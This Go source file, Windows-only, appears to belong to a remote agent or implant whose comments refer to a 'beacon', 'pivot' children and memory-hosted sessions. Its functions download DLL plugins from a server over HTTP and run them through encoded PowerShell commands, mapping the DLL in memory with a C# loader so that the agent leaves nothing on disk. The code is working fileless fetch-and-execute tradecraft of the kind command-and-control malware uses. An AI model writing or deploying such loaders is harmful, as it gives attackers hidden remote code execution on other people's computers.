//go:build windows

package main

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"net/http"
	"os"
	"runtime"
	"strings"
	"time"
)

// loadPluginPEPowershellHost executes a plugin from a memory-hosted session
// while keeping the sacrificial child process the plugin model requires.
// Instead of re-executing this agent's image (inside a loader host that path
// names powershell.exe), a bounded Windows PowerShell child hosts the
// identical --plugin-child contract: the DLL bytes travel the standard
// length-prefixed stdin frame, the child maps them in memory with an
// Add-Type compiled C# mapper, and the export result returns over stdout.
// Nothing is written to disk — no agent image, no plugin file — exactly like
// the copy-of-self plugin child. A bad plugin crashes only the child, never
// the agent or its host. The child launches through the same
// runPluginCommand identity path as every other plugin child. Plugins that
// opt into the Windows loader (RMMRequiresWindowsLoader) are staged to a
// temporary file and loaded through a --plugin-library-child PowerShell
// child so that CRT initialization and TLS callbacks run correctly; the
// staged file is removed after the child exits, keeping the agent image
// off disk.
func loadPluginPEPowershellHost(client *http.Client, cfg *config, url, exportName, input string) (string, error) {
	ctx, cancel := context.WithTimeout(agentContext, pluginRunTimeout)
	defer cancel()
	return loadPluginPEPowershellHostContext(ctx, client, cfg, url, exportName, input)
}

// loadPluginPEPowershellHostContext is the context-aware form used by both
// one-shot and long-lived channel plugins from a memory-hosted session.
// The caller owns cancellation so a persistent pivot child cannot outlive
// the beacon process during shutdown — the same contract as
// loadPluginPEContext for on-disk sessions.
func loadPluginPEPowershellHostContext(ctx context.Context, client *http.Client, cfg *config, url, exportName, input string) (result string, resultErr error) {
	if runtime.GOARCH != "amd64" {
		return "", errors.New("PE plugins require the windows/amd64 agent build")
	}
	data, err := requestContext(ctx, client, cfg, http.MethodGet, url, values(cfg), nil)
	if err != nil {
		return "", fmt.Errorf("plugin download failed: %w", err)
	}
	if len(data) == 0 || len(data) > 512*1024*1024 || len(input) > 4096 || !pluginExportPattern.MatchString(exportName) {
		return "", errors.New("invalid plugin size, input size, or export name")
	}
	useWindowsLoader, err := pluginRequiresWindowsLoader(data)
	if err != nil {
		return "", err
	}
	if useWindowsLoader {
		// The plugin requires CRT/TLS initialization that the C# manual
		// mapper cannot provide. Stage the DLL to a temporary file and
		// load it through the Windows loader in a PowerShell child, then
		// clean up. Only the transient plugin file touches disk — the
		// agent image stays in memory.
		return loadPluginPEPowershellLibraryHost(ctx, data, exportName, input)
	}
	executable, err := windowsPowerShellExecutable()
	if err != nil {
		return "", err
	}
	script := pluginPowershellHostScript(exportName)
	cmd := newBoundedCommand(ctx, executable,
		"-NoLogo", "-NoProfile", "-NonInteractive", "-EncodedCommand", winrmEncodedCommand(script))
	cmd.Stdin = framePluginForChild(data, input)
	var stdout, stderr bytes.Buffer
	cmd.WaitDelay = 2 * time.Second
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	if err := runPluginCommand(cmd); err != nil {
		if errors.Is(ctx.Err(), context.DeadlineExceeded) {
			return "", fmt.Errorf("plugin timed out after %s", pluginRunTimeout)
		}
		if ctx.Err() != nil {
			return "", ctx.Err()
		}
		message := strings.TrimSpace(stderr.String())
		if message == "" {
			message = err.Error()
		}
		return "", fmt.Errorf("plugin child failed: %s", message)
	}
	return strings.TrimRight(stdout.String(), "\x00\r\n"), nil
}

// loadPluginPEPowershellLibraryHost stages a Windows-loader plugin to a
// temporary file and runs it through a PowerShell child that calls
// LoadLibraryExW. This path exists for in-memory sessions that need to
// execute plugins requiring CRT initialization or TLS callbacks (such as
// document-embeddings-autonomous.dll with its statically linked ONNX
// Runtime). The temporary file is protected by the same DACL as the
// on-disk plugin staging path and is removed after the child exits.
func loadPluginPEPowershellLibraryHost(ctx context.Context, data []byte, exportName, input string) (result string, resultErr error) {
	path, cleanup, err := stageWindowsPlugin(data)
	if err != nil {
		return "", fmt.Errorf("stage plugin for in-memory library host: %w", err)
	}
	defer func() { resultErr = errors.Join(resultErr, cleanup()) }()
	executable, err := windowsPowerShellExecutable()
	if err != nil {
		return "", err
	}
	script := pluginPowershellLibraryHostScript(exportName, path)
	cmd := newBoundedCommand(ctx, executable,
		"-NoLogo", "-NoProfile", "-NonInteractive", "-EncodedCommand", winrmEncodedCommand(script))
	cmd.Stdin = strings.NewReader(input)
	var stdout, stderr bytes.Buffer
	cmd.WaitDelay = 2 * time.Second
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	if err := runPluginCommand(cmd); err != nil {
		if errors.Is(ctx.Err(), context.DeadlineExceeded) {
			return "", fmt.Errorf("plugin timed out after %s", pluginRunTimeout)
		}
		if ctx.Err() != nil {
			return "", ctx.Err()
		}
		message := strings.TrimSpace(stderr.String())
		if message == "" {
			message = err.Error()
		}
		return "", fmt.Errorf("plugin child failed: %s", message)
	}
	// Best-effort cleanup of the staged file once the child has exited and
	// released its handle. The deferred cleanup() already handles this, but
	// an eager removal shortens the window.
	_ = os.Remove(path)
	return strings.TrimRight(stdout.String(), "\x00\r\n"), nil
}
